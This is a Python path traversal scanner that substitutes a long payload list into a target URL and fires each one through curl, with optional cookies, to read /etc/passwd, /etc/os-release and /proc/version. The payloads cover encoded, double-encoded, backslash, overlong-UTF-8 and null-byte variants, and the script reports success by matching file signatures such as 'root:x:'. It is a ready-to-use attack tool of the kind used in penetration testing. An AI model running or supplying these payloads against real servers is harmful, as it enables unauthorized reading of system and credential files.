
import subprocess
import sys
import os
import urllib.parse as urllib_parse

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from colors import COLOR_GREEN, COLOR_RED, COLOR_YELLOW, RESET

STATUS_COLOR = {
    "VULNERABLE": COLOR_GREEN,
    "ERROR": COLOR_RED,
    "NOT DETECTED": COLOR_YELLOW,
}


SIGNATURES = {
    "/etc/passwd": [
        "root:x:",
        ":x:0:0:",
        "daemon:x:",
        "nobody:x:",
    ],
    "/etc/os-release": [
        "PRETTY_NAME=",
        "VERSION_ID=",
    ],
    "/proc/version": [
        "Linux version",
        "gcc version",
        "GNU",
    ],
}


PAYLOADS = [

    ("../../etc/passwd", "/etc/passwd"),
    ("../../../etc/passwd", "/etc/passwd"),
    ("../../../../etc/passwd", "/etc/passwd"),
    ("../../../../../etc/passwd", "/etc/passwd"),
    ("../../../../../../etc/passwd", "/etc/passwd"),
    ("../../../../../../../etc/passwd", "/etc/passwd"),
    ("./../../etc/passwd", "/etc/passwd"),
    (".././../etc/passwd", "/etc/passwd"),

    ("..//..//etc/passwd", "/etc/passwd"),
    ("..///..///etc/passwd", "/etc/passwd"),
    ("....//....//etc/passwd", "/etc/passwd"),
    ("..\\..\\etc\\passwd", "/etc/passwd"),
    ("../..\\etc/passwd", "/etc/passwd"),
    ("..\\../etc/passwd", "/etc/passwd"),
    ("../../..\\etc/passwd", "/etc/passwd"),

    ("../../etc/./passwd", "/etc/passwd"),
    ("../../etc//passwd", "/etc/passwd"),
    ("../../etc/../etc/passwd", "/etc/passwd"),
    ("....//....//....//etc/passwd", "/etc/passwd"),

    ("..%2f..%2fetc%2fpasswd", "/etc/passwd"),
    ("..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd"),
    ("..%2F..%2Fetc%2Fpasswd", "/etc/passwd"),
    ("%2e%2e%2f%2e%2e%2fetc%2fpasswd", "/etc/passwd"),
    ("%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "/etc/passwd"),
    ("%2E%2E%2F%2E%2E%2Fetc%2Fpasswd", "/etc/passwd"),

    ("..%252f..%252fetc%252fpasswd", "/etc/passwd"),
    ("%252e%252e%252f%252e%252e%252fetc%252fpasswd", "/etc/passwd"),
    ("..%252f..%252f..%252fetc%252fpasswd", "/etc/passwd"),

    ("..%5c..%5cetc%5cpasswd", "/etc/passwd"),
    ("..%5C..%5Cetc%5Cpasswd", "/etc/passwd"),
    ("..%255c..%255cetc%255cpasswd", "/etc/passwd"),

    ("..%c0%ae%c0%ae%2fetc%2fpasswd", "/etc/passwd"),
    ("..%c0%af..%c0%afetc%c0%afpasswd", "/etc/passwd"),
    ("..%uff0f..%uff0fetc%uff0fpasswd", "/etc/passwd"),

    ("../../etc/passwd?", "/etc/passwd"),
    ("../../etc/passwd#", "/etc/passwd"),
    ("../../etc/passwd%3f", "/etc/passwd"),
    ("../../etc/passwd%23", "/etc/passwd"),
    ("../../etc/passwd%00", "/etc/passwd"),
    ("../../etc/passwd%00.png", "/etc/passwd"),
    ("../../etc/passwd.", "/etc/passwd"),

    ("/etc/passwd", "/etc/passwd"),
    ("....//....//....//etc/passwd", "/etc/passwd"),
    ("..;/..;/etc/passwd", "/etc/passwd"),

    ("../../etc/os-release", "/etc/os-release"),
    ("../../../etc/os-release", "/etc/os-release"),
    ("../../../../etc/os-release", "/etc/os-release"),
    ("./../../etc/os-release", "/etc/os-release"),
    ("..//..//etc/os-release", "/etc/os-release"),
    ("....//....//etc/os-release", "/etc/os-release"),
    ("..\\..\\etc\\os-release", "/etc/os-release"),
    ("../../etc/./os-release", "/etc/os-release"),
    ("../../etc//os-release", "/etc/os-release"),
    ("..%2f..%2fetc%2fos-release", "/etc/os-release"),
    ("%2e%2e%2f%2e%2e%2fetc%2fos-release", "/etc/os-release"),
    ("..%252f..%252fetc%252fos-release", "/etc/os-release"),
    ("..%5c..%5cetc%5cos-release", "/etc/os-release"),
    ("../../etc/os-release%00", "/etc/os-release"),
    ("/etc/os-release", "/etc/os-release"),

    ("../../proc/version", "/proc/version"),
    ("../../../proc/version", "/proc/version"),
    ("../../../../proc/version", "/proc/version"),
    ("./../../proc/version", "/proc/version"),
    ("..//..//proc/version", "/proc/version"),
    ("....//....//proc/version", "/proc/version"),
    ("..\\..\\proc\\version", "/proc/version"),
    ("../../proc/./version", "/proc/version"),
    ("../../proc//version", "/proc/version"),
    ("..%2f..%2fproc%2fversion", "/proc/version"),
    ("%2e%2e%2f%2e%2e%2fproc%2fversion", "/proc/version"),
    ("..%252f..%252fproc%252fversion", "/proc/version"),
    ("..%5c..%5cproc%5cversion", "/proc/version"),
    ("../../proc/version%00", "/proc/version"),
    ("/proc/version", "/proc/version"),
]


def build_commands(url_template: str, payload: str, verbose: bool = False, method: str = "GET", cookie_jar: str = None):
    target_url = url_template.replace("FUZZ", payload)

    base = ["curl", "-s", "-i", "--compressed", "--max-time", "10"]
    if verbose:
        base.append("-v")
    if cookie_jar:
        base += ["-b", cookie_jar]

    if method.upper() == "POST":
        parsed = urllib_parse.urlsplit(target_url)
        body = parsed.query
        post_url = urllib_parse.urlunsplit((parsed.scheme, parsed.netloc, parsed.path, "", parsed.fragment))
        post_base = base + ["-X", "POST", "--data", body]
        cmd_normal = post_base + [post_url]
        cmd_path_as_is = post_base + ["--path-as-is", post_url]
        return target_url, cmd_normal, cmd_path_as_is

    cmd_normal = base + [target_url]
    cmd_path_as_is = base + ["--path-as-is", target_url]
    return target_url, cmd_normal, cmd_path_as_is


def run_curl(cmd):
    try:
        proc = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            timeout=15,
        )
        return proc.stdout, proc.stderr, proc.returncode
    except (subprocess.TimeoutExpired, OSError):
        return None, None, -1


def check_signatures(response_body: str, target_file: str) -> bool:
    if not response_body:
        return False
    sigs = SIGNATURES.get(target_file, [])
    return any(sig in response_body for sig in sigs)


def classify(body, returncode: int, target_file: str) -> str:
    if body is None or returncode != 0:
        return "ERROR"
    if check_signatures(body, target_file):
        return "VULNERABLE"
    return "NOT DETECTED"


def scan_stream(url_template: str, verbose: bool = False, debug_log_path: str = "curl_debug.log", method: str = "GET", cookie_jar: str = None):
    if "FUZZ" not in url_template:
        raise ValueError("Target URL must contain the FUZZ placeholder")

    log_file = open(debug_log_path, "a") if verbose else None

    try:
        for payload, target_file in PAYLOADS:
            target_url, cmd_normal, cmd_path_as_is = build_commands(url_template, payload, verbose, method, cookie_jar)

            for mode_name, cmd in (("normal", cmd_normal), ("path-as-is", cmd_path_as_is)):
                body, debug, returncode = run_curl(cmd)
                status = classify(body, returncode, target_file)

                if log_file and debug:
                    log_file.write(
                        f"\n===== {target_file} | {mode_name} | {payload} | {status} =====\n"
                    )
                    log_file.write(f"$ {' '.join(cmd)}\n")
                    log_file.write(debug)
                    log_file.flush()

                yield {
                    "payload": payload,
                    "target_file": target_file,
                    "mode": mode_name,
                    "status": status,
                    "url": target_url,
                    "returncode": returncode,
                }
    finally:
        if log_file:
            log_file.close()


def scan(url_template: str, verbose: bool = False, debug_log_path: str = "curl_debug.log", method: str = "GET", cookie_jar: str = None):
    return list(scan_stream(url_template, verbose=verbose, debug_log_path=debug_log_path, method=method, cookie_jar=cookie_jar))


def print_result(r, done: int, total: int):
    color = STATUS_COLOR.get(r["status"], "")
    print(
        f"{color}({done}/{total}) [{r['status']:<13}] mode={r['mode']:<10} "
        f"file={r['target_file']:<16} payload={r['payload']}{RESET}",
        flush=True,
    )


if __name__ == "__main__":
    if len(sys.argv) < 2 or len(sys.argv) > 3:
        print("Usage: python3 path_traversal.py <url_with_FUZZ> [-v]")
        sys.exit(1)

    target = sys.argv[1]
    verbose_flag = "-v" in sys.argv[2:]

    if "FUZZ" not in target:
        print("Error: Target URL must contain the FUZZ placeholder")
        sys.exit(1)

    total = len(PAYLOADS) * 2
    done = 0
    vulnerable = []
    errors = []

    print(f"Starting scan: {total} requests ({len(PAYLOADS)} payloads x 2 modes)...")
    if verbose_flag:
        print("Verbose curl traces are being logged to curl_debug.log (not printed here).")
    print()

    for result in scan_stream(target, verbose=verbose_flag):
        done += 1
        print_result(result, done, total)
        if result["status"] == "VULNERABLE":
            vulnerable.append(result)
        elif result["status"] == "ERROR":
            errors.append(result)

    print()
    if vulnerable:
        print(f"{COLOR_GREEN}Summary: VULNERABLE findings:{RESET}")
        for r in vulnerable:
            print(f"{COLOR_GREEN}  - {r['target_file']} via [{r['mode']}] payload={r['payload']}{RESET}")
    else:
        print(f"{COLOR_YELLOW}Summary: No signatures matched (NOT DETECTED for all payloads).{RESET}")

    if errors:
        print(f"{COLOR_RED}{len(errors)} request(s) errored (timeouts/connection failures) "
              f"-- these were NOT confirmed as safe, they simply failed to complete.{RESET}")
        if verbose_flag:
            print(f"{COLOR_RED}See curl_debug.log for details.{RESET}")
